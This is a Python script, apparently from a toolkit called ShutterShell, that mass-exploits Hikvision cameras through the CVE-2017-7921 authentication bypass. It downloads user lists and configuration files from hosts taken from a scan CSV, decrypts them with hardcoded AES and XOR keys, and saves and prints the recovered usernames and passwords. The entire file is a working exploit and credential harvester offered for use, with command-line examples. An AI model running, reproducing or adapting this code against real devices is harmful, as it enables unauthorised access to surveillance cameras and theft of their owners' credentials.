#!/usr/bin/env python3
"""
ShutterShell - Config Extractor
Extracts and decrypts Hikvision configs from scan results.
"""
import csv
import os
import re
import sys
import time
from itertools import cycle

import requests
from Crypto.Cipher import AES
from loguru import logger

# Disable SSL warnings
requests.packages.urllib3.disable_warnings()


def config_decryptor(data):
    """Decrypt Hikvision config file and extract credentials.

    Args:
        data: Binary config data from /System/configurationFile

    Returns:
        (username, password) tuple
    """
    def add_to_16(s):
        while len(s) % 16 != 0:
            s += b'\0'
        return s

    def xore(data, key=bytearray([0x73, 0x8B, 0x55, 0x44])):
        return bytes(a ^ b for a, b in zip(data, cycle(key)))

    def decrypt(ciphertext, hex_key='279977f62f6cfd2d91cd75b889ce0c9a'):
        key = bytes.fromhex(hex_key)
        ciphertext = add_to_16(ciphertext)
        cipher = AES.new(key, AES.MODE_ECB)
        plaintext = cipher.decrypt(ciphertext[AES.block_size:])
        return plaintext.rstrip(b"\0")

    def strings(file):
        chars = r"A-Za-z0-9/\-:.,_$%'()[\]<> "
        shortestReturnChar = 2
        regExp = '[%s]{%d,}' % (chars, shortestReturnChar)
        pattern = re.compile(regExp)
        return pattern.findall(file)

    xor = xore(decrypt(data))
    res = strings(xor.decode('ISO-8859-1'))
    idx = -res[::-1].index('admin')
    user, passwd = res[idx - 1], res[idx]
    return user, passwd


def extract_config(ip, port, timeout=5):
    """Download and decrypt Hikvision config from a vulnerable target.

    Args:
        ip: Target IP address
        port: Target port
        timeout: Request timeout in seconds

    Returns:
        dict with config data or None if failed
    """
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Connection': 'close',
    }

    # Unauthenticated auth token (admin:11 base64)
    auth_token = 'YWRtaW46MTEK'

    # Try multiple config endpoints
    config_urls = [
        f"http://{ip}:{port}/System/configurationFile?auth={auth_token}",
        f"http://{ip}:{port}/ISAPI/System/configurationFile?auth={auth_token}",
    ]

    user_list_url = f"http://{ip}:{port}/Security/users?auth={auth_token}"

    result = {
        'ip': ip,
        'port': port,
        'status': 'failed',
        'username': '',
        'password': '',
        'device_info': {},
        'config_file': None,
    }

    session = requests.Session()
    session.headers.update(headers)

    # First try to get user list
    try:
        r = session.get(user_list_url, timeout=timeout, verify=False)
        if r.status_code == 200 and 'userName' in r.text:
            result['status'] = 'user_list_leaked'
            # Parse user list
            users = re.findall(r'<userName>(.*?)</userName>', r.text)
            if users:
                result['device_info']['users'] = users
    except Exception as e:
        logger.debug(f"User list fetch failed for {ip}:{port}: {e}")

    # Try to get and decrypt config
    for url in config_urls:
        try:
            r = session.get(url, timeout=timeout * 2, verify=False)
            if r.status_code == 200 and len(r.content) > 100:
                result['config_file'] = r.content
                result['status'] = 'config_downloaded'

                # Try to decrypt
                try:
                    user, passwd = config_decryptor(r.content)
                    result['username'] = user
                    result['password'] = passwd
                    result['status'] = 'decrypted'
                    break
                except Exception as e:
                    logger.debug(f"Decryption failed for {ip}:{port}: {e}")
                    # Still have the config, just can't decrypt
                    result['status'] = 'config_downloaded'
        except Exception as e:
            logger.debug(f"Config fetch failed for {ip}:{port}: {e}")

    return result


def save_results(results, output_dir):
    """Save extracted configs to files.

    Args:
        results: List of result dicts
        output_dir: Directory to save results
    """
    os.makedirs(output_dir, exist_ok=True)

    # Save summary CSV
    csv_path = os.path.join(output_dir, 'extracted_configs.csv')
    with open(csv_path, 'w', newline='') as f:
        writer = csv.writer(f)
        writer.writerow(['ip', 'port', 'status', 'username', 'password'])
        for r in results:
            writer.writerow([r['ip'], r['port'], r['status'], r['username'], r['password']])

    # Save individual config files
    configs_dir = os.path.join(output_dir, 'configs')
    os.makedirs(configs_dir, exist_ok=True)

    for r in results:
        if r['config_file']:
            filename = f"{r['ip']}-{r['port']}-config.bin"
            filepath = os.path.join(configs_dir, filename)
            with open(filepath, 'wb') as f:
                f.write(r['config_file'])

    # Print summary
    print(f"\n{'='*60}")
    print(f"CONFIG EXTRACTION RESULTS")
    print(f"{'='*60}")
    print(f"Total targets: {len(results)}")
    print(f"Configs downloaded: {sum(1 for r in results if r['config_file'])}")
    print(f"Successfully decrypted: {sum(1 for r in results if r['status'] == 'decrypted')}")
    print(f"\nResults saved to: {output_dir}/")
    print(f"  - extracted_configs.csv")
    print(f"  - configs/ ({sum(1 for r in results if r['config_file'])} files)")
    print(f"{'='*60}\n")

    # Print discovered credentials
    decrypted = [r for r in results if r['status'] == 'decrypted']
    if decrypted:
        print(f"\nDISCOVERED CREDENTIALS:")
        print(f"{'-'*60}")
        for r in decrypted:
            print(f"  {r['ip']}:{r['port']}  →  {r['username']}:{r['password']}")
        print(f"{'-'*60}\n")


def main():
    import argparse

    parser = argparse.ArgumentParser(
        description='ShutterShell Config Extractor - Extract Hikvision configs from scan results',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python extract_configs.py -i results.csv -o extracted
  python extract_configs.py -i results.csv -o extracted -t 10
        """
    )
    parser.add_argument('-i', '--input', required=True, help='Input results.csv from scan')
    parser.add_argument('-o', '--output', default='extracted_configs', help='Output directory (default: extracted_configs)')
    parser.add_argument('-t', '--timeout', type=int, default=5, help='Request timeout in seconds (default: 5)')
    parser.add_argument('--delay', type=float, default=0.5, help='Delay between requests in seconds (default: 0.5)')

    args = parser.parse_args()

    # Read results.csv
    if not os.path.exists(args.input):
        print(f"Error: {args.input} not found")
        sys.exit(1)

    targets = []
    with open(args.input, 'r') as f:
        reader = csv.reader(f)
        for row in reader:
            if len(row) >= 6:
                ip, port, product = row[0], row[1], row[2]
                vul = row[5] if len(row) > 5 else ''
                # Filter for config leak vulnerabilities
                if 'config-leak' in vul or 'cve-2017-7921' in vul:
                    targets.append((ip, port))

    # Deduplicate
    targets = list(set(targets))

    if not targets:
        print("No config leak vulnerabilities found in results.csv")
        sys.exit(0)

    print(f"\nFound {len(targets)} targets with config leak vulnerabilities")
    print(f"Starting extraction...\n")

    results = []
    for i, (ip, port) in enumerate(targets, 1):
        print(f"[{i}/{len(targets)}] Extracting config from {ip}:{port}...", end=' ')
        sys.stdout.flush()

        result = extract_config(ip, port, args.timeout)
        results.append(result)

        if result['status'] == 'decrypted':
            print(f"✓ {result['username']}:{result['password']}")
        elif result['status'] == 'config_downloaded':
            print(f"~ config downloaded (decryption failed)")
        else:
            print(f"✗ failed")

        if i < len(targets):
            time.sleep(args.delay)

    save_results(results, args.output)


if __name__ == '__main__':
    main()
